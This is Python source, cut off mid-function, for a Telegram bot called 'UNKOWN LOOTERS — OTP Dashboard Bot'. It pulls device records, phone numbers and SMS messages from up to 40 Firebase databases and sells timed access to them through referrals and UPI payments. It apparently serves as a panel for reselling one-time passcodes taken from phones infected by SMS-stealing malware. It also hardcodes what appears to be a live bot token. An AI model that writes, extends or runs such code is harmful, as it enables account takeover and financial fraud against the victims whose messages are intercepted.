#!/usr/bin/env python3
"""
UNKOWN LOOTERS — OTP Dashboard Bot
- Multi-Firebase (40)
- Force Join + Captcha Verification
- Referral System (1 refer = 3 hours)
- Channel leave → referrer access revoke
- Admin unlimited access
- SMS monitor auto-stop on access revoke
- SMS monitor idle timeout (10 min no button tap)
- Admin Gift Access (single user / all users)
- Buy Packages (multi package: price + hours)
- Admin UPI set/remove + QR payment
- Payment proof (screenshot + 12-digit UTR) → Admin Approve/Reject
"""

import os
import re
import json
import time
import asyncio
import logging
import gc
import random
from html import escape as html_escape
from collections import Counter
from datetime import datetime
from typing import Optional, Dict, List, Tuple, Set

import aiohttp
from telegram import (
    Bot,
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
)
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ChatJoinRequestHandler,
    filters,
    ContextTypes,
)

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "9070671242:AAGZYRY4VVC9hh4v2iKGqv82WzV4DCmFwxg").strip()
ADMIN_IDS = [int(x) for x in os.getenv("ADMIN_IDS", "6361596911").split(",") if str(x).strip().isdigit()] or [6361596911]

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
logger = logging.getLogger("UnkownLootersOTP")

# ============================================================
# CONSTANTS
# ============================================================
FB_REQUEST_TIMEOUT = 10
FB_RETRY_MAX = 1
FB_RETRY_BACKOFF = 1.2
FB_CLIENTS_MAX_BYTES = 50 * 1024 * 1024
FB_MESSAGES_LIMIT = 5
MAX_FIREBASES = 40
CLEANUP_INTERVAL = 60
SMS_MONITOR_INTERVAL = 1
SMS_MONITOR_DURATION = 300
SMS_MONITOR_IDLE_TIMEOUT = 600  # 10 minutes no button tap → auto stop
ADMIN_PANEL_EDIT_INTERVAL = 5
# Welcome media — video first, photo fallback
# NOTE: gofile page URL often fails as Telegram media. Prefer a direct .mp4 CDN link in WELCOME_VIDEO_URL.
WELCOME_VIDEO_URL = os.getenv("WELCOME_VIDEO_URL", "https://gofile.io/d/QEMoN2UZ")
WELCOME_IMAGE_URL = os.getenv("WELCOME_IMAGE_URL", "welcome.png")


# ============================================================
# PREMIUM / CUSTOM EMOJI (Telegram custom_emoji_id)
# ============================================================
PE = {
    "announce": "5424818078833715060",   # 📢
    "fireheart": "5258417847352199367",  # ❤‍🔥
    "diamond": "5258457030338844822",    # 💎
    "cool": "6204263190319081111",       # 😎
    "laugh": "6217725679409040232",      # 😂
    "check": "6298670698948724690",      # ✅
    "vip": "6219549292458150316",        # Vip
    "party": "6289549584276392140",      # 🥳
    "star": "5370784581341422520",       # ⭐
    "online": "5188234920639632382",     # 🟢
    "tada": "5193209274452425995",       # 🎉
    "zap": "5199785165735367039",        # ⚡
    "warn": "5447644880824181073",       # ⚠️
    "alert": "6325465685648475757",      # 🚨
    "red": "6278097874320365653",        # 🔴
    "key": "5307843983102204243",        # 🔑
    "crown": "6057868409696165778",      # 👑
    "eyes": "6098136562774579060",       # 👀
    "chart": "5231200819986047254",      # 📊
    "unlock": "5296369303661067030",     # 🔓
    "lock": "5296369303661067030",       # 🔒
    "plane": "5372849966689566579",      # ✈️
    "fire": "5289722755871162900",       # 🔥
    "pumpkin": "5368309348739074032",    # 🎃
    "back": "5352759161945867747",       # 🔙
    "rocket": "5372917041193828849",     # 🚀
    "gift": "5359664288241829619",       # 🎁
    "bell": "6206508629286196237",       # 🔔
    "hourglass": "6206118633370818254",  # ⌛
    "mail": "6206112371308500200",       # ✉️
    "search": "6206446249181189526",     # 🔍
    "free": "6203750195130274981",       # 🆓
    "cross": "6206110936789423908",      # ❌
    "down": "6204177183598974956",       # ⬇️
    "flag": "6206259022966822614",       # 🚩
    "heartfire": "6206041890895172990",  # ❤️‍🔥
    "pin": "6206190608432764318",        # 📌
    "shield": "6203944611119897090",     # 🛡
}

PE_FALLBACK = {
    "announce": "📢",
    "fireheart": "❤‍🔥",
    "diamond": "💎",
    "cool": "😎",
    "laugh": "😂",
    "check": "✅",
    "vip": "Vip",
    "party": "🥳",
    "star": "⭐",
    "online": "🟢",
    "tada": "🎉",
    "zap": "⚡",
    "warn": "⚠️",
    "alert": "🚨",
    "red": "🔴",
    "key": "🔑",
    "crown": "👑",
    "eyes": "👀",
    "chart": "📊",
    "unlock": "🔓",
    "lock": "🔒",
    "plane": "✈️",
    "fire": "🔥",
    "pumpkin": "🎃",
    "back": "🔙",
    "rocket": "🚀",
    "gift": "🎁",
    "bell": "🔔",
    "hourglass": "⌛",
    "mail": "✉️",
    "search": "🔍",
    "free": "🆓",
    "cross": "❌",
    "down": "⬇️",
    "flag": "🚩",
    "heartfire": "❤️‍🔥",
    "pin": "📌",
    "shield": "🛡",
}


def pe(name: str) -> str:
    """HTML custom emoji tag for messages (parse_mode=HTML)."""
    eid = PE.get(name)
    fb = PE_FALLBACK.get(name, "")
    if not eid:
        return fb
    return f'<tg-emoji emoji-id="{eid}">{fb}</tg-emoji>'


def pe_id(name: str) -> str:
    """Raw custom_emoji_id for button icons."""
    return PE.get(name, "")


# Referral / Joining bonus defaults (admin can change via panel → bot_settings.json)
DEFAULT_REFERRAL_HOURS = 3
DEFAULT_JOINING_BONUS_HOURS = 1.0  # 0 = disabled
REFERRAL_HOURS = DEFAULT_REFERRAL_HOURS  # runtime fallback label only

# Gift
GIFT_ACCESS_MAX_HOURS = 24 * 365  # 1 year max per gift

# Files
FORCE_JOIN_FILE = os.getenv("FORCE_JOIN_FILE", "force_join_channels.json")
JOIN_REQUESTS_FILE = os.getenv("JOIN_REQUESTS_FILE", "pending_join_requests.json")
USER_IDS_FILE = os.getenv("USER_IDS_FILE", "bot_users.json")
MAINTENANCE_FILE = os.getenv("MAINTENANCE_FILE", "maintenance_mode.json")
GLOBAL_FB_FILE = os.getenv("GLOBAL_FB_FILE", "global_firebases.json")
GLOBAL_DEVICE_CACHE_FILE = os.getenv("GLOBAL_DEVICE_CACHE_FILE", "global_devices_cache.json")
CAPTCHA_STATE_FILE = os.getenv("CAPTCHA_STATE_FILE", "captcha_state.json")
REFERRAL_DB_FILE = os.getenv("REFERRAL_DB_FILE", "referrals.json")
PACKAGES_FILE = os.getenv("PACKAGES_FILE", "buy_packages.json")
UPI_CONFIG_FILE = os.getenv("UPI_CONFIG_FILE", "upi_config.json")
PAYMENTS_FILE = os.getenv("PAYMENTS_FILE", "payment_requests.json")
BOT_SETTINGS_FILE = os.getenv("BOT_SETTINGS_FILE", "bot_settings.json")
CONTACT_ADMIN_USERNAME = "UNKOWN_LOOTERS"

ACCESS_CHECK_INTERVAL = 30
ADMIN_DEVICE_REFRESH_INTERVAL = 180

DEFAULT_CHANNELS = [
    {"id": "@UNKOWN_LOOTERS", "label": "@UNKOWN_LOOTERS", "url": "https://t.me/UNKOWN_LOOTERS"},
]


# ============================================================
# FILE HELPERS
# ============================================================
def _parse_channel_items(raw: str):
    channels = []
    for item in raw.split(","):
        item = item.strip()
        if not item:
            continue
        parts = [part.strip() for part in item.split("|", 2)]
        identifier = parts[0]
        label = parts[1] if len(parts) > 1 and parts[1] else identifier
        join_url = parts[2] if len(parts) > 2 and parts[2] else (
            f"https://t.me/{identifier.lstrip('@')}"
            if identifier.startswith("@") else "")
        channels.append({"id": identifier, "label": label, "url": join_url})
    return channels


def _load_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, list):
            return [item for item in saved if isinstance(item, dict) and item.get("id")]
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        pass
    return list(DEFAULT_CHANNELS)


def _save_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "w", encoding="utf-8") as fh:
            json.dump(REQUIRED_CHANNELS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save force-join channels: %s", exc)


def _load_join_requests() -> Dict[str, List[int]]:
    """channel_id -> list of user_ids who sent join request (not yet necessarily approved)."""
    try:
        with open(JOIN_REQUESTS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            out = {}
            for k, v in data.items():
                if isinstance(v, list):
                    out[str(k)] = [int(x) for x in v if str(x).lstrip("-").isdigit()]
            return out
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError, ValueError):
        pass
    return {}


def _save_join_requests():
    try:
        payload = {k: sorted(set(v)) for k, v in PENDING_JOIN_REQUESTS.items()}
        with open(JOIN_REQUESTS_FILE, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save join requests: %s", exc)


def record_join_request(channel_id: str, user_id: int) -> None:
    cid = str(channel_id)
    lst = PENDING_JOIN_REQUESTS.setdefault(cid, [])
    if int(user_id) not in lst:
        lst.append(int(user_id))
        _save_join_requests()
        logger.info("[JOIN-REQ] recorded uid=%s channel=%s", user_id, cid)


def has_join_request(channel_id: str, user_id: int) -> bool:
    return int(user_id) in set(PENDING_JOIN_REQUESTS.get(str(channel_id), []) or [])


def clear_join_request(channel_id: str, user_id: int) -> None:
    cid = str(channel_id)
    lst = PENDING_JOIN_REQUESTS.get(cid) or []
    if int(user_id) in lst:
        PENDING_JOIN_REQUESTS[cid] = [x for x in lst if x != int(user_id)]
        _save_join_requests()



def _load_user_ids():
    try:
        with open(USER_IDS_FILE, "r", encoding="utf-8") as fh:
            values = json.load(fh)
        return {int(value) for value in values}
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError, ValueError):
        return set()


def _save_user_ids():
    try:
        with open(USER_IDS_FILE, "w", encoding="utf-8") as fh:
            json.dump(sorted(known_users), fh)
    except OSError as exc:
        logger.warning("could not save user ids: %s", exc)


def _load_maintenance_mode() -> bool:
    try:
        with open(MAINTENANCE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", False)) if isinstance(saved, dict) else bool(saved)
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return False


def _save_maintenance_mode():
    try:
        with open(MAINTENANCE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": maintenance_mode}, fh)
    except OSError as exc:
        logger.warning("could not save maintenance mode: %s", exc)


def _load_captcha_enabled() -> bool:
    try:
        with open(CAPTCHA_STATE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", True)) if isinstance(saved, dict) else True
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return True


def _save_captcha_enabled():
    try:
        with open(CAPTCHA_STATE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": captcha_enabled}, fh)
    except OSError as exc:
        logger.warning("could not save captcha state: %s", exc)


def _load_global_firebases():
    try:
        with open(GLOBAL_FB_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, list):
            return []
        out = []
        for i, item in enumerate(saved):
            if isinstance(item, dict) and item.get("url"):
                u = str(item["url"]).strip().rstrip("/")
                while u.endswith(".json"):
                    u = u[:-5].rstrip("/")
                if "firebaseio.com" in u or "firebasedatabase.app" in u:
                    tag = str(item.get("tag") or f"FB{i + 1}")
                    out.append((u, tag))
        return out
    except Exception:
        return []


def _save_global_firebases():
    try:
        payload = [{"url": url, "tag": tag} for url, tag in global_fb_list]
        with open(GLOBAL_FB_FILE, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save global firebases: %s", exc)


def _retag_global_firebases():
    global global_fb_list
    global_fb_list = [(url, f"FB{i + 1}") for i, (url, _) in enumerate(global_fb_list)]


# ============================================================
# GLOBAL STATE
# ============================================================
REQUIRED_CHANNELS = _load_required_channels()
PENDING_JOIN_REQUESTS: Dict[str, List[int]] = _load_join_requests()
maintenance_mode = _load_maintenance_mode()
captcha_enabled = _load_captcha_enabled()
global_fb_list = _load_global_firebases()
_last_refresh_time: float = time.monotonic()

known_users = _load_user_ids()
user_access_state: Dict[int, bool] = {}
verified_access_users: Set[int] = set()

# ---- Referral DB ----
_referral_lock = asyncio.Lock()


def _load_referral_db() -> Dict[str, dict]:
    try:
        with open(REFERRAL_DB_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_referral_db():
    try:
        with open(REFERRAL_DB_FILE, "w", encoding="utf-8") as fh:
            json.dump(REFERRAL_DB, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save referral db: %s", exc)


REFERRAL_DB: Dict[str, dict] = _load_referral_db()

# ---- Buy Packages / UPI / Payments ----
_packages_lock = asyncio.Lock()
_payments_lock = asyncio.Lock()


def _load_packages() -> List[dict]:
    try:
        with open(PACKAGES_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, list):
            out = []
            for item in data:
                if not isinstance(item, dict):
                    continue
                try:
                    pid = str(item.get("id") or "").strip()
                    price = float(item.get("price", 0))
                    hours = float(item.get("hours", 0))
                    if not pid or price <= 0 or hours <= 0:
                        continue
                    out.append({
                        "id": pid,
                        "price": round(price, 2),
                        "hours": round(hours, 2),
                        "label": str(item.get("label") or f"₹{price:g} / {hours:g}h").strip(),
                        "active": bool(item.get("active", True)),
                    })
                except (TypeError, ValueError):
                    continue
            return out
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return []


def _save_packages():
    try:
        with open(PACKAGES_FILE, "w", encoding="utf-8") as fh:
            json.dump(BUY_PACKAGES, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save packages: %s", exc)


def _load_upi_config() -> dict:
    try:
        with open(UPI_CONFIG_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return {
                "upi_id": str(data.get("upi_id") or "").strip(),
                "payee_name": str(data.get("payee_name") or "UNKOWN LOOTERS").strip() or "UNKOWN LOOTERS",
            }
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {"upi_id": "", "payee_name": "UNKOWN LOOTERS"}


def _save_upi_config():
    try:
        with open(UPI_CONFIG_FILE, "w", encoding="utf-8") as fh:
            json.dump(UPI_CONFIG, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save upi config: %s", exc)


def _load_payments() -> Dict[str, dict]:
    try:
        with open(PAYMENTS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_payments():
    try:
        with open(PAYMENTS_FILE, "w", encoding="utf-8") as fh:
            json.dump(PAYMENT_REQUESTS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save payments: %s", exc)


BUY_PACKAGES: List[dict] = _load_packages()
UPI_CONFIG: dict = _load_upi_config()
PAYMENT_REQUESTS: Dict[str, dict] = _load_payments()


def _load_bot_settings() -> dict:
    try:
        with open(BOT_SETTINGS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_bot_settings(settings: dict):
    try:
        with open(BOT_SETTINGS_FILE, "w", encoding="utf-8") as fh:
            json.dump(settings, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save bot settings: %s", exc)


BOT_SETTINGS: dict = _load_bot_settings()


def get_referral_hours() -> float:
    """Admin-configurable hours granted per successful referral."""
    try:
        val = BOT_SETTINGS.get("referral_hours", DEFAULT_REFERRAL_HOURS)
        hours = float(val)
        if hours <= 0:
            return float(DEFAULT_REFERRAL_HOURS)
        return hours
    except (TypeError, ValueError):
        return float(DEFAULT_REFERRAL_HOURS)


def get_referral_seconds() -> int:
    return int(get_referral_hours() * 3600)


def set_referral_hours(hours: float) -> float:
    global BOT_SETTINGS
    hours = float(hours)
    if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
        raise ValueError(f"Hours 0 se bade aur {GIFT_ACCESS_MAX_HOURS} se kam hone chahiye")
    BOT_SETTINGS["referral_hours"] = round(hours, 2)
    _save_bot_settings(BOT_SETTINGS)
    return BOT_SETTINGS["referral_hours"]


def get_joining_bonus_hours() -> float:
    """Hours given once to a brand-new user on first /start. 0 = disabled."""
    try:
        val = BOT_SETTINGS.get("joining_bonus_hours", DEFAULT_JOINING_BONUS_HOURS)
        hours = float(val)
        if hours < 0:
            return float(DEFAULT_JOINING_BONUS_HOURS)
        return hours
    except (TypeError, ValueError):
        return float(DEFAULT_JOINING_BONUS_HOURS)


def set_joining_bonus_hours(hours: float) -> float:
    global BOT_SETTINGS
    hours = float(hours)
    if hours < 0 or hours > GIFT_ACCESS_MAX_HOURS:
        raise ValueError(f"Hours 0 (off) se {GIFT_ACCESS_MAX_HOURS} tak allowed hain")
    BOT_SETTINGS["joining_bonus_hours"] = round(hours, 2)
    _save_bot_settings(BOT_SETTINGS)
    return BOT_SETTINGS["joining_bonus_hours"]


def try_grant_joining_bonus(user_id: int) -> float:
    """
    Grant one-time joining bonus to a new user.
    Returns hours granted (0 if skipped / already claimed / disabled).
    """
    if user_id in ADMIN_IDS:
        return 0.0
    rec = _ensure_user_record(user_id)
    if rec.get("joining_bonus_claimed"):
        return 0.0
    hours = get_joining_bonus_hours()
    if hours <= 0:
        rec["joining_bonus_claimed"] = True
        _save_referral_db()
        return 0.0
    grant_access(user_id, int(hours * 3600))
    rec["joining_bonus_claimed"] = True
    _save_referral_db()
    logger.info("[JOIN BONUS] uid=%s hours=%s", user_id, hours)
    return hours


def _bold_num(value) -> str:
    """Convert number to mathematical bold digits (matches bot font style)."""
    s = f"{value:g}" if isinstance(value, float) else str(value)
    out = []
    for ch in s:
        if ch.isdigit():
            out.append(chr(0x1D7EC + int(ch)))
        else:
            out.append(ch)
    return "".join(out)


def referral_hours_text() -> str:
    """e.g. '𝟭 𝗥𝗘𝗙𝗘𝗥 = 𝟯 𝗛𝗢𝗨𝗥𝗦 𝗔𝗖𝗖𝗘𝗦𝗦' with live hours."""
    h = get_referral_hours()
    return f"{pe('gift')} 𝟭 𝗥𝗘𝗙𝗘𝗥 = {_bold_num(h)} 𝗛𝗢𝗨𝗥𝗦 𝗔𝗖𝗖𝗘𝗦𝗦"


def _next_package_id() -> str:
    existing = {str(p.get("id")) for p in BUY_PACKAGES}
    n = 1
    while f"pkg_{n}" in existing:
        n += 1
    return f"pkg_{n}"


def _get_package(pkg_id: str) -> Optional[dict]:
    for p in BUY_PACKAGES:
        if str(p.get("id")) == str(pkg_id):
            return p
    return None


def _build_upi_pay_url(amount: float, note: str = "OTP Access") -> Optional[str]:
    upi = (UPI_CONFIG.get("upi_id") or "").strip()
    if not upi:
        return None
    from urllib.parse import quote
    name = quote(str(UPI_CONFIG.get("payee_name") or "UNKOWN LOOTERS"))
    am = f"{float(amount):.2f}"
    tn = quote(str(note)[:40])
    return f"upi://pay?pa={quote(upi)}&pn={name}&am={am}&cu=INR&tn={tn}"


def _qr_image_url(data: str) -> str:
    from urllib.parse import quote
    return (
        "https://api.qrserver.com/v1/create-qr-code/"
        f"?size=320x320&margin=10&data={quote(data)}"
    )


def _is_valid_utr(text: str) -> bool:
    digits = re.sub(r"\D", "", text or "")
    return len(digits) == 12


def _next_payment_id() -> str:
    n = 1
    while f"pay_{n}" in PAYMENT_REQUESTS:
        n += 1
    return f"pay_{n}"


_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number)[\s:]*([6-9]\d{9})\b', re.IGNORECASE),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
]


# ============================================================
# REFERRAL HELPERS
# ============================================================
def _ensure_user_record(user_id: int) -> dict:
    uid = str(user_id)
    if uid not in REFERRAL_DB:
        REFERRAL_DB[uid] = {
            "access_expires_at": 0.0,
            "referrals": [],
            "referred_by": None,
            "referral_count": 0,
            "expired_notified": False,
            "cooldown_until": 0.0,
            "captcha_verified": False,
            "joining_bonus_claimed": False,
        }
    else:
        rec = REFERRAL_DB[uid]
        rec.setdefault("access_expires_at", 0.0)
        rec.setdefault("referrals", [])
        rec.setdefault("referred_by", None)
        rec.setdefault("referral_count", len(rec.get("referrals", [])))
        rec.setdefault("expired_notified", False)
        rec.setdefault("cooldown_until", 0.0)
        rec.setdefault("captcha_verified", False)
        rec.setdefault("joining_bonus_claimed", False)
    return REFERRAL_DB[uid]


def get_remaining_seconds(user_id: int) -> float:
    if user_id in ADMIN_IDS:
        return float('inf')
    rec = _ensure_user_record(user_id)
    return max(0.0, rec.get("access_expires_at", 0.0) - time.time())


def has_access(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return get_remaining_seconds(user_id) > 0


def format_remaining_time(user_id: int) -> str:
    if user_id in ADMIN_IDS:
        return "Unlimited ♾️"
    remaining = get_remaining_seconds(user_id)
    if remaining <= 0:
        return "Expired"
    total_minutes = int(remaining // 60)
    hours = total_minutes // 60
    minutes = total_minutes % 60
    if hours > 0 and minutes > 0:
        return f"{hours}h {minutes}m"
    elif hours > 0:
        return f"{hours}h"
    return f"{minutes}m"


def grant_access(user_id: int, seconds: int):
    rec = _ensure_user_record(user_id)
    now = time.time()
    current = rec.get("access_expires_at", 0.0)
    if current < now:
        rec["access_expires_at"] = now + seconds
    else:
        rec["access_expires_at"] = current + seconds
    rec["expired_notified"] = False
    _save_referral_db()


def revoke_access(user_id: int):
    rec = _ensure_user_record(user_id)
    rec["access_expires_at"] = 0.0
    rec["expired_notified"] = False
    _save_referral_db()


async def process_referral(referrer_id: int, referred_id: int) -> dict:
    async with _referral_lock:
        if referrer_id == referred_id:
            return {"success": False, "reason": "self_referral"}
        if referrer_id in ADMIN_IDS:
            return {"success": False, "reason": "admin_referrer"}
        if str(referrer_id) not in REFERRAL_DB:
            return {"success": False, "reason": "invalid_referrer"}
        ref_rec = _ensure_user_record(referrer_id)
        new_rec = _ensure_user_record(referred_id)
        if new_rec.get("referred_by") is not None:
            return {"success": False, "reason": "already_referred"}
        if referred_id in ref_rec.get("referrals", []):
            return {"success": False, "reason": "duplicate"}
        now = time.time()
        ref_seconds = get_referral_seconds()
        current_expiry = ref_rec.get("access_expires_at", 0.0)
        if current_expiry < now:
            ref_rec["access_expires_at"] = now + ref_seconds
        else:
            ref_rec["access_expires_at"] = current_expiry + ref_seconds
        ref_rec["expired_notified"] = False
        ref_rec.setdefault("referrals", []).append(referred_id)
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        new_rec["referred_by"] = referrer_id
        _save_referral_db()
        return {
            "success": True,
            "reason": "ok",
            "referrer_remaining": format_remaining_time(referrer_id),
        }


async def check_referred_user_left(referred_id: int):
    """When a referred user leaves channel, revoke referrer's access too."""
    try:
        uid = str(referred_id)
        if uid not in REFERRAL_DB:
            return None
        rec = REFERRAL_DB[uid]
        referrer_id = rec.get("referred_by")
        if not referrer_id:
            return None
        referrer_uid = str(referrer_id)
        if referrer_uid not in REFERRAL_DB:
            return None
        ref_rec = REFERRAL_DB[referrer_uid]
        if referred_id not in ref_rec.get("referrals", []):
            return None
        ref_rec["referrals"] = [
            r for r in ref_rec.get("referrals", []) if r != referred_id
        ]
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        revoke_access(referrer_id)
        rec["referred_by"] = None
        _save_referral_db()
        logger.info(
            "[REFERRAL] User %s left channel → referrer %s access revoked",
            referred_id, referrer_id
        )
        return referrer_id
    except Exception as exc:
        logger.error("[REFERRAL] check_referred_user_left error: %s", exc)
        return None


# ============================================================
# FIREBASE HELPERS
# ============================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None


def _load_global_device_cache():
    try:
        with open(GLOBAL_DEVICE_CACHE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, dict) or not isinstance(saved.get("devices"), dict):
            return {"devices": {}, "online_count": 0, "offline_count": 0,
                    "per_fb": {}, "updated_at": ""}
        if "per_fb" not in saved:
            saved["per_fb"] = {}
        return saved
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return {"devices": {}, "online_count": 0, "offline_count": 0,
                "per_fb": {}, "updated_at": ""}


def _save_global_device_cache(cache):
    try:
        tmp = f"{GLOBAL_DEVICE_CACHE_FILE}.tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(cache, fh, ensure_ascii=False)
        os.replace(tmp, GLOBAL_DEVICE_CACHE_FILE)
    except OSError as exc:
        logger.warning("could not save device cache: %s", exc)


global_device_cache = _load_global_device_cache()


def fb_host_short(url: str) -> str:
    try:
        s = url.replace("https://", "").replace("http://", "")
        s = s.replace(".firebaseio.com", "").replace(".firebasedatabase.app", "")
        return s.split(".")[0][:30]
    except Exception:
        return url[:30]


def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    base = base_url.rstrip("/")
    p = (path or "").strip("/")
    q = (query or "").strip().lstrip("?")
    url = f"{base}/{p}/.json" if p else f"{base}/.json"
    if q:
        url += f"?{q}"
    return url


async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_CLIENTS_MAX_BYTES, retries=FB_RETRY_MAX):
    last_err = ""
    for attempt in range(retries + 1):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413:
                    return None, "TOO_LARGE", "HTTP 413"
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, "TOO_LARGE", f"CL {cl}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE", "too big"
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, "ACCESS_DENIED", f"HTTP {status}"
                if status == 404:
                    return None, "NOT_FOUND", "HTTP 404"
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "TIMEOUT", last_err
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "HTTP_ERROR", last_err
                if status >= 400:
                    return None, "HTTP_ERROR", f"HTTP {status}"
                if not text or text == "null":
                    return None, "EMPTY_DATA", "null/empty"
                try:
                    data = json.loads(text)
                except json.JSONDecodeError:
                    return None, "INVALID_JSON", "json decode"
                if data is None:
                    return None, "EMPTY_DATA", "null"
                return data, "SUCCESS", ""
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "TIMEOUT", last_err
        except aiohttp.ClientError as e:
            last_err = f"{type(e).__name__}"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "CONNECTION_ERROR", last_err
        except Exception as e:
            return None, "OTHER_ERROR", str(e)[:80]
    return None, "OTHER_ERROR", last_err or "retries exhausted"


def _get_device_name(info, cid):
    if not isinstance(info, dict):
        return cid
    for key in ("modelName", "model", "deviceName", "name"):
        v = info.get(key)
        if v and str(v).strip() and str(v) != "-":
            return str(v).strip()
    return cid


def _get_mob_no(info):
    if not isinstance(info, dict):
        return ""
    raw = (info.get("mobNo") or info.get("mob_no") or info.get("mobile")
           or info.get("phoneNumber") or info.get("phone") or "")
    if not raw:
        return ""
    digits = re.sub(r"\D", "", str(raw))
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    return ""


def _newest_messages(msgs, limit=FB_MESSAGES_LIMIT):
    if not isinstance(msgs, dict):
        return []
    try:
        keys = sorted(msgs.keys(), key=lambda x: int(x), reverse=True)
    except (TypeError, ValueError):
        keys = list(msgs.keys())[::-1]
    return [msgs[k] for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _newest_with_keys(msgs, limit=FB_MESSAGES_LIMIT):
    if isinstance(msgs, list):
        out = []
        for i, value in list(enumerate(msgs))[-limit:][::-1]:
            if isinstance(value, dict):
                out.append((str(i), value))
        return out
    if not isinstance(msgs, dict):
        return []

    def _sort_token(k):
        s = str(k)
        try:
            return (0, int(s), "")
        except (TypeError, ValueError):
            return (1, 0, s)

    keys = sorted(msgs.keys(), key=_sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        v = msgs.get(k)
        if isinstance(v, dict):
            out.append((str(k), v))
    return out


def _extract_msg_body(m: dict) -> str:
    if not isinstance(m, dict):
        return ""
    for key in ("body", "message", "msg", "text", "content",
                "sms", "smsBody", "messageBody", "SMS", "msgBody"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return ""


def _extract_msg_sender(m: dict) -> str:
    if not isinstance(m, dict):
        return "Unknown"
    for key in ("sender", "from", "address", "number", "phone",
